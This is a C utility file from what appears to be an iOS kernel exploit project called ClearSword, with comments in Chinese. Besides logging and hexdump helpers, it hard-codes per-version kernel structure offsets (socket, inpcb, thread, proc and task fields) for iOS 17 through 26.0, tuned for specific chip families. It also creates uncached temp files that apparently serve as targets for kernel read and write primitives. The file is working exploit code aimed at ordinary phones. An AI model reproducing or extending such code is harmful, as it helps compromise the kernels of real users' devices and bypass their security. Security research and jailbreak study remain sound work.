#include "utils.h"

#include <fcntl.h>
#include <stdarg.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/sysctl.h>
#include <sys/utsname.h>
#include <time.h>
#include <unistd.h>

/* ============================================================
 * 日志：stderr（屏幕）+ Documents/ClearSword_run.log（文件）
 *   屏幕只显示最后 30 行，阶段 A~G 会被滚掉，所以必须落文件。
 * ============================================================ */

static FILE *g_log_fp = NULL;
static char g_log_path[PATH_MAX];
static size_t g_log_bytes = 0;

#define DS_LOG_MAX_BYTES (4 * 1024 * 1024)

const char *ds_log_path(void) {
    return g_log_path;
}

static int g_log_file_on = 1;

void ds_log_file_set(int on) {
    g_log_file_on = on;
}

void ds_log_open_file(void) {
    if (g_log_fp) {
        return;
    }
    const char *home = getenv("HOME");
    if (!home) {
        return;
    }
    snprintf(g_log_path, sizeof(g_log_path), "%s/Documents/ClearSword_run.log", home);
    /*
     * BUILD 42：改成追加模式。
     * 诊断版靠日志定位崩溃点，而 "w" 会在下次启动时把上一次崩溃前的日志清掉，
     * 一重启证据就没了。改成 "a" 后每次运行追加一段，崩溃现场能留着。
     */
    g_log_fp = fopen(g_log_path, "a");
    g_log_bytes = 0;
    if (!g_log_fp) {
        g_log_path[0] = '\0';
        return;
    }
    {
        long sz = ftell(g_log_fp);
        if (sz > 0) {
            g_log_bytes = (size_t)sz;
        }
    }
    time_t now = time(NULL);
    struct tm tmv;
    memset(&tmv, 0, sizeof(tmv));
    localtime_r(&now, &tmv);
    fprintf(g_log_fp, "==== ClearSword run %04d-%02d-%02d %02d:%02d:%02d ====\n",
            tmv.tm_year + 1900, tmv.tm_mon + 1, tmv.tm_mday,
            tmv.tm_hour, tmv.tm_min, tmv.tm_sec);
    fflush(g_log_fp);
}

void ds_log_emit(const char *tag, const char *fmt, ...) {
    char msg[2048];
    va_list ap;
    va_start(ap, fmt);
    vsnprintf(msg, sizeof(msg), fmt, ap);
    va_end(ap);

    fprintf(stderr, "%s%s\n", tag, msg);
    if (g_log_fp && g_log_file_on && g_log_bytes < DS_LOG_MAX_BYTES) {
        int n = fprintf(g_log_fp, "%s%s\n", tag, msg);
        if (n > 0) {
            g_log_bytes += (size_t)n;
        }
        fflush(g_log_fp);
    }
}

void* reverse_memmem(const void* haystack, size_t haystack_len, const void* needle, size_t needle_len) {
    if (needle_len == 0) return (void*)haystack;

    if (haystack_len < needle_len) return NULL;

    const char* h = (const char*)haystack;
    const char* n = (const char*)needle;

    for (size_t i = haystack_len - needle_len + 1; i-- > 0;) {
        if (memcmp(h + i, n, needle_len) == 0) {
            return (void*)(h + i);
        }
    }

    return NULL;
}

void hexdump(const void* data, size_t size) {
    char ascii[17];
    size_t i, j;
    ascii[16] = '\0';
    for (i = 0; i < size; ++i) {
        printf("%02X ", ((unsigned char*)data)[i]);
        if (((unsigned char*)data)[i] >= ' ' && ((unsigned char*)data)[i] <= '~') {
            ascii[i % 16] = ((unsigned char*)data)[i];
        } else {
            ascii[i % 16] = '.';
        }
        if ((i + 1) % 8 == 0 || i + 1 == size) {
            printf(" ");
            if ((i + 1) % 16 == 0) {
                printf("|  %s \n", ascii);
            } else if (i + 1 == size) {
                ascii[(i + 1) % 16] = '\0';
                if ((i + 1) % 16 <= 8) {
                    printf(" ");
                }
                for (j = (i + 1) % 16; j < 16; ++j) {
                    printf("   ");
                }
                printf("|  %s \n", ascii);
            }
        }
    }
}

// thanks wh1te4ver for offsets
int offsets_init(void) {
    char version[32] = {};
    size_t version_len = sizeof(version);
    sysctlbyname("kern.osproductversion", version, &version_len, NULL, 0);

    sscanf(version, "%d.%d", &g_offsets.ios_major_version, &g_offsets.ios_minor_version);
    LOG("Running on iOS %s", version);

    // same for all
    g_offsets.inpcb_inp_socket = 0x40;
    g_offsets.proc_p_ro = 0x18;
    g_offsets.proc_ro_task = 0x8;
    g_offsets.task_map = 0x28;
    if (OS_VERSION_AT_LEAST(26, 1)) {
        LOG_ERR("Unsupported version: %s", version);
        return -1;
    } else if (OS_VERSION_AT_LEAST(26, 0)) {
        g_offsets.inpcb_icmp6filt = 0x148;
        g_offsets.socket_so_count = 0x23c;
        g_offsets.socket_so_background_thread = 0x298;
        g_offsets.thread_t_ro = 0x390;  // TODO: this changes a lot and with different devices
        g_offsets.thread_ro_proc = 0x18;
    } else if (OS_VERSION_AT_LEAST(18, 0)) {
        g_offsets.inpcb_icmp6filt = 0x148;
        g_offsets.socket_so_count = 0x254;
        g_offsets.socket_so_background_thread = 0x2b0;
        /*
         * thread->t_tro 随 iOS 18 小版本 + CPU 家族变化（公开 offset 表）：
         *   iOS 18.0/18.1 基础 0x378，A15+ 为 0x390
         *   iOS 18.4  A15+ 为 0x390（18.5 沿用这一档）
         *   iOS 18.6  A15+ 为 0x398
         * ClearSword 原本硬编码 0x378（非 A15+ 的基础值），
         * 在 iPhone 15(A16) 上会取到错误的 thread_ro，
         * 进而让 self_proc 变成垃圾指针、p_ro 读出 0。
         */
        g_offsets.thread_t_ro = 0x390;
        g_offsets.thread_ro_proc = 0x18;
        g_offsets.proc_p_ro = 0x18;
        g_offsets.proc_ro_task = 0x8;
        g_offsets.task_map = 0x28;
        g_offsets.proc_p_list = 0x0;
        g_offsets.proc_p_pid = 0x60;
        g_offsets.proc_p_name = 0x57d;
    } else if (OS_VERSION_AT_LEAST(17, 4)) {
        g_offsets.inpcb_icmp6filt = 0x148;
        g_offsets.socket_so_count = 0x254;
        g_offsets.socket_so_background_thread = 0x2b0;
        g_offsets.thread_t_ro = 0x3a0;  // TODO: this changes a lot and with different devices
        g_offsets.thread_ro_proc = 0x18;
    } else if (OS_VERSION_AT_LEAST(17, 1)) {
        g_offsets.inpcb_icmp6filt = 0x148;
        g_offsets.socket_so_count = 0x24c;
        g_offsets.socket_so_background_thread = 0x2a8;
        g_offsets.thread_t_ro = 0x368;  // TODO: this changes a lot and with different devices
        g_offsets.thread_ro_proc = 0x18;
    } else {
        g_offsets.inpcb_icmp6filt = 0x150;
        g_offsets.socket_so_count = 0x22c;
        g_offsets.socket_so_background_thread = 0x288;  // TODO: check
        g_offsets.thread_t_ro = 0x358;                  // TODO: this changes a lot and with different devices
        g_offsets.thread_ro_proc = 0x10;
    }
    return 0;
}

char* get_device_machine(void) {
    // identify device
    if (g_ctx.device_machine[0] != '\0') {
        return g_ctx.device_machine;
    }

    struct utsname uts = {};
    uname(&uts);
    snprintf(g_ctx.device_machine, sizeof(g_ctx.device_machine), "%s", uts.machine);
    LOG("Running on %s", g_ctx.device_machine);
    return g_ctx.device_machine;
}

static void create_target_file(char* path) {
    FILE* fp = fopen(path, "wb");
    // default_file_content is set to random marker
    fwrite(g_ctx.default_file_content, 1, g_ctx.target_file_size, fp);
    fclose(fp);
}

void init_target_file(void) {
    // original does calloc, we've already allocated it in the global context, so set both to 0
    memset(g_ctx.read_file_path, 0, sizeof(g_ctx.read_file_path));
    memset(g_ctx.write_file_path, 0, sizeof(g_ctx.write_file_path));
    confstr(_CS_DARWIN_USER_TEMP_DIR, g_ctx.read_file_path, sizeof(g_ctx.read_file_path));
    confstr(_CS_DARWIN_USER_TEMP_DIR, g_ctx.write_file_path, sizeof(g_ctx.write_file_path));
    snprintf(g_ctx.read_file_path + strlen(g_ctx.read_file_path), sizeof(g_ctx.read_file_path) - strlen(g_ctx.read_file_path), "/%08x", arc4random());
    snprintf(g_ctx.write_file_path + strlen(g_ctx.write_file_path), sizeof(g_ctx.write_file_path) - strlen(g_ctx.write_file_path), "/%08x", arc4random());

    // creates file at temp
    create_target_file(g_ctx.read_file_path);
    create_target_file(g_ctx.write_file_path);

    g_ctx.read_fd = open(g_ctx.read_file_path, O_RDWR);
    g_ctx.write_fd = open(g_ctx.write_file_path, O_RDWR);

    LOG("read_fd: %x", g_ctx.read_fd);
    LOG("write_fd: %x", g_ctx.write_fd);

    // files will be deleted when fd is closed
    remove(g_ctx.read_file_path);
    remove(g_ctx.write_file_path);

    // no cache
    fcntl(g_ctx.read_fd, F_NOCACHE, 1);
    fcntl(g_ctx.write_fd, F_NOCACHE, 1);
}
